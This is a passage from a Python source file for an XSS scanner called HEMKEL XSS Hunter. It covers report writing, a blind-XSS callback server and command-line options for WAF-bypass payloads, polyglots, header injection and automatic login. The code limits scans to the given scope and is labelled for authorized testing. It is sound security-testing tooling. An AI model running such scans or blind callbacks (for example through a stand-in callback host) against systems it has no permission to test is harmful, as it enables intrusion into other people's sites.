                  f"- Eksekusi browser: {f['browser_execution']}",
                  f"- Severity: {f['severity_candidate']}",
                  f"- Evidence: `{json.dumps(f['evidence'], ensure_ascii=False)}`",
                  f"- Reproduksi: {f['reproduction']}", ""]
    if observations:
        lines += ["## Observasi (bukan finding)", ""]
        lines += [f"- {o.get('url','')} {o.get('param','')}: {o['note']}"
                  for o in observations]
    (out_dir / "report.md").write_text("\n".join(lines) + "\n", encoding="utf-8")

    rows = "".join(
        f"<tr><td>{html_mod.escape(f['verdict'])}</td><td>{html_mod.escape(f['type'])}</td>"
        f"<td>{html_mod.escape(str(f['param']))}</td><td>{html_mod.escape(f['context'])}</td>"
        f"<td><code>{html_mod.escape(f['payload'])}</code></td>"
        f"<td>{html_mod.escape(f['url'])}</td></tr>" for f in pub)
    (out_dir / "report.html").write_text(
        "<!doctype html><meta charset=utf-8><title>HEMKEL XSS Hunter</title>"
        "<style>body{font-family:system-ui;margin:2rem;background:#0d1117;color:#e6edf3}"
        "table{border-collapse:collapse}td,th{border:1px solid #30363d;padding:.4rem .6rem;"
        "font-size:.85rem;word-break:break-all}code{color:#7ee787}</style>"
        f"<h1>HEMKEL XSS Hunter</h1><p>Target: {html_mod.escape(', '.join(meta['targets']))} "
        f"| {len(pub)} finding/indikasi | request: {meta['requests']}</p>"
        "<table><tr><th>Verdict</th><th>Tipe</th><th>Param</th><th>Konteks</th>"
        f"<th>Payload</th><th>URL</th></tr>{rows}</table>"
        "<p>Detail &amp; evidence: report.md / report.json. Semua payload di-escape "
        "di halaman ini.</p>", encoding="utf-8")
    return {"json": str(out_dir / "report.json"), "md": str(out_dir / "report.md"),
            "html": str(out_dir / "report.html")}


# ----------------------------------------------------------------------- CLI
def blind_server_main(argv) -> int:
    ap = argparse.ArgumentParser(
        prog="xss_hunter.py blind-server",
        description="Callback server blind XSS (catat hit token/domain/title, "
                    "tanpa mencuri cookie/data).")
    ap.add_argument("--port", type=int, default=8890)
    ap.add_argument("--host", default="127.0.0.1",
                    help="default 127.0.0.1; pakai tunnel/reverse-proxy HTTPS "
                         "untuk callback dari internet, atau 0.0.0.0 dengan sadar risiko")
    ap.add_argument("--admin-token-env", default="HEMKEL_BLIND_ADMIN_TOKEN",
                    help="env var token admin untuk /hits (dibuat acak bila kosong)")
    args = ap.parse_args(argv)
    token = os.environ.get(args.admin_token_env) or secrets.token_hex(16)
    server = create_blind_server(args.port, args.host, token)
    port = server.server_address[1]
    print(f"[*] Blind callback server: http://{args.host}:{port}/", flush=True)
    print(f"[*] Pakai di scanner: --blind-url http://{args.host}:{port} "
          f"--blind-admin-url http://{args.host}:{port}", flush=True)
    print(f"[*] Admin token /hits: {token}  (jangan dibagikan; "
          f"set {args.admin_token_env} untuk token tetap)", flush=True)
    print("[*] Untuk target internet, callback harus bisa dijangkau browser "
          "korban/admin — gunakan domain/tunnel HTTPS milikmu.", flush=True)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] berhenti")
    return 0


def main(argv=None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    if argv and argv[0] == "blind-server":
        return blind_server_main(argv[1:])
    if argv and argv[0] in ("--check-update", "--self-update", "--rollback",
                            "--update-url"):
        import updater
        try:
            if argv[0] == "--update-url":
                if len(argv) < 2:
                    print("pakai: --update-url <url update.json>")
                    return 2
                cfg = updater.load_config()
                cfg["update_url"] = argv[1]
                updater.save_config(cfg)
                print(f"[*] URL update disimpan: {argv[1]}")
                return 0
            if argv[0] == "--check-update":
                info = updater.check_update()
                print(f"[*] {info['message']}")
                if info.get("notes"):
                    print(f"    catatan rilis: {info['notes']}")
                return 2 if info["update_available"] else 0
            if argv[0] == "--self-update":
                result = updater.apply_update()
                print(f"[*] {result['message']}")
                return 0
            result = updater.rollback()
            print(f"[*] {result['message']}")
            return 0 if result["rolled_back"] else 1
        except Exception as e:
            print(f"[!] update gagal: {e}")
            return 1
    ap = argparse.ArgumentParser(
        prog="xss_hunter.py",
        description="Context-aware reflected/stored/DOM/blind XSS scanner. "
                    "Hanya untuk target dalam scope izin ujimu. "
                    "Subcommand: blind-server (callback blind XSS).")
    ap.add_argument("targets", nargs="+", help="URL target (boleh banyak / mass mode)")
    ap.add_argument("--scope", action="append", default=[],
                    help="host tambahan yang boleh disentuh (repeatable)")
    ap.add_argument("--depth", type=int, default=2, help="kedalaman crawl (default 2)")
    ap.add_argument("--max-pages", type=int, default=50)
    ap.add_argument("--max-requests", type=int, default=500, help="budget request total")
    ap.add_argument("--delay", type=float, default=0.1, help="jeda antar request (detik)")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--header", action="append", default=[], help='"Nama: nilai" (repeatable)')
    ap.add_argument("--cookie-env", default="HEMKEL_XSS_COOKIE",
                    help="env var berisi cookie test account (tidak ditulis ke report)")
    ap.add_argument("--data", help='POST data manual, mis. "q=test&page=1"')
    ap.add_argument("--param", help="hanya uji parameter ini")
    ap.add_argument("--no-crawl", action="store_true", help="jangan ikuti link")
    ap.add_argument("--no-deep", dest="deep", action="store_false",
                    help="matikan deep crawl (iframe/data-*/script mining/"
                         "hidden parameter/robots/sitemap); default deep ON")
    ap.add_argument("--browser", action="store_true",
                    help="verifikasi eksekusi via headless Chromium (Playwright)")
    ap.add_argument("--insecure", action="store_true", help="abaikan verifikasi TLS (lab)")
    ap.add_argument("--out", default="xss-report", help="folder laporan")
    # --- agresif / bypass / polyglot / custom ---
    ap.add_argument("--waf-bypass", action="store_true",
                    help="varian bypass WAF/filter agresif + double-encoding "
                         "bila payload standar gagal")
    ap.add_argument("--polyglot", action="store_true",
                    help="coba payload polyglot multi-konteks")
    ap.add_argument("--payload", action="append", default=[],
                    help="payload custom, placeholder {TOKEN} (repeatable, maks 20)")
    ap.add_argument("--payload-file",
                    help="file payload custom, satu per baris, placeholder {TOKEN}")
    # --- JSON API ---
    ap.add_argument("--json", dest="json_body",
                    help='template JSON body API, mis. \'{"q":"test","user":{"name":"x"}}\' '
                         "— semua leaf diuji")
    ap.add_argument("--json-file", help="file template JSON body")
    ap.add_argument("--json-method", default="POST",
                    choices=["POST", "PUT", "PATCH"])
    # --- login otomatis (akun test sendiri) ---
    ap.add_argument("--login-url", help="URL halaman login; login dulu sebelum crawl")
    ap.add_argument("--login-user-env", default="HEMKEL_XSS_USER")
    ap.add_argument("--login-pass-env", default="HEMKEL_XSS_PASS")
    ap.add_argument("--login-success-text",
                    help="teks penanda login sukses di halaman hasil")
    ap.add_argument("--login-user-field", help="nama field username (auto bila kosong)")
    ap.add_argument("--login-pass-field", help="nama field password (auto bila kosong)")
    # --- blind XSS ---
    ap.add_argument("--blind-url",
                    help="callback blind XSS: base URL callback server atau "
                         "template berisi {TOKEN}, mis. https://cb.example/c/{TOKEN}.js")
    ap.add_argument("--blind-admin-url",
                    help="base URL callback server bawaan untuk cek hit")
    ap.add_argument("--blind-admin-token-env", default="HEMKEL_BLIND_ADMIN_TOKEN")
    ap.add_argument("--blind-wait", type=float, default=0,
                    help="detik menunggu callback sebelum cek hit (maks 120)")
    ap.add_argument("--header-xss", action="store_true",
                    help="uji reflected+blind XSS via header "
                         "(User-Agent, Referer, X-Forwarded-For, dll)")
    ap.add_argument("--header-name", action="append", default=[],
                    help="header tambahan untuk --header-xss (repeatable)")
    args = ap.parse_args(argv)

    targets = [t if "://" in t else "https://" + t for t in args.targets]
    scope = {urllib.parse.urlparse(t).netloc.lower() for t in targets}
    scope |= {s.lower() for s in args.scope}
    if args.login_url:
        if "://" not in args.login_url:
            args.login_url = "https://" + args.login_url
        scope.add(urllib.parse.urlparse(args.login_url).netloc.lower())
    headers = {"User-Agent": f"HEMKEL-XSS-Hunter/{VERSION} (authorized testing)"}
    for h in args.header:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    cookie = os.environ.get(args.cookie_env)
    if cookie and not args.login_url:
        headers["Cookie"] = cookie

    # wiring opsi lanjutan ke Scanner (atribut yang dibaca via Scanner.opt)
    args.custom_payloads = list(args.payload)
    if args.payload_file:
        lines = Path(args.payload_file).read_text(encoding="utf-8").splitlines()
        args.custom_payloads += [ln for ln in lines if ln.strip()
                                 and not ln.strip().startswith("#")]
    args.custom_payloads = args.custom_payloads[:20]
    args.json_template = None
    json_raw = args.json_body
    if args.json_file:
        json_raw = Path(args.json_file).read_text(encoding="utf-8")
    if json_raw:
        try:
            args.json_template = json.loads(json_raw)
        except json.JSONDecodeError as e:
            ap.error(f"--json tidak valid: {e}")
    args.login_username = os.environ.get(args.login_user_env)
    args.login_password = os.environ.get(args.login_pass_env)
    if args.login_url and (args.login_username is None or
                           args.login_password is None):
        ap.error(f"--login-url butuh env {args.login_user_env} dan "
                 f"{args.login_pass_env} (kredensial akun test sendiri, "
                 "tidak lewat argumen CLI agar tidak masuk shell history)")
    args.blind_admin_token = os.environ.get(args.blind_admin_token_env, "")
    args.header_names = (HEADER_XSS_DEFAULT + args.header_name
                         if args.header_xss else [])

    client = Client(scope, headers, args.timeout, args.delay,
                    args.max_requests, args.insecure)
    scanner = Scanner(client, args)
    print(f"[*] HEMKEL XSS Hunter v{VERSION} — scope: {', '.join(sorted(scope))}")
    scanner.run(targets)
    if args.login_url:
        print(f"[*] Login: {scanner.login_status}")
    browser_status = "tidak diminta (--browser untuk verifikasi eksekusi)"
    if args.browser:
        browser_status = browser_verify(scanner.findings)
        print(f"[*] Browser: {browser_status}")

    meta = {"tool": f"hemkel-xss-hunter/{VERSION}", "targets": targets,
            "scope": sorted(scope), "requests": client.requests_made,
            "pages": len(scanner.pages), "params_tested": len(scanner.targets),
            "browser": browser_status, "login": scanner.login_status,
            "api_endpoints_discovered": scanner.api_endpoints,
            "skipped_dangerous_paths": scanner.skipped_dangerous}
    paths = write_reports(Path(args.out), meta, scanner.findings, scanner.observations)

    confirmed = [f for f in scanner.findings
                 if f["verdict"] in ("REFLECTION-CONFIRMED", "EXECUTION-CONFIRMED",
                                     "BLIND-CONFIRMED", "BLIND-RENDER-CONFIRMED")]
    blind_sent = [f for f in scanner.findings if f["verdict"] == "BLIND-SENT"]
    dom = [f for f in scanner.findings if f["verdict"] == "DOM-INDICATION"]
    print(f"\n=== VERDICT: {len(confirmed)} CONFIRMED, {len(blind_sent)} BLIND-SENT "
          f"(menunggu callback), {len(dom)} DOM-INDICATION, "
          f"{len(scanner.observations)} observasi ===")
    for f in scanner.findings:
        print(f"[{f['verdict']}] {f['type']} {f['method']} param={f['param']} "
              f"context={f['context']}\n  payload: {f['payload']}\n  url: {f['url']}")
    if not scanner.findings:
        print("NO CONFIRMED FINDINGS pada permukaan yang diuji "
              f"({len(scanner.pages)} halaman, {len(scanner.targets)} parameter, "
              f"{client.requests_made} request).")
    print(f"\nLaporan: {paths['md']} | {paths['json']} | {paths['html']}")
    return 1 if confirmed else 0


if __name__ == "__main__":
    sys.exit(main())
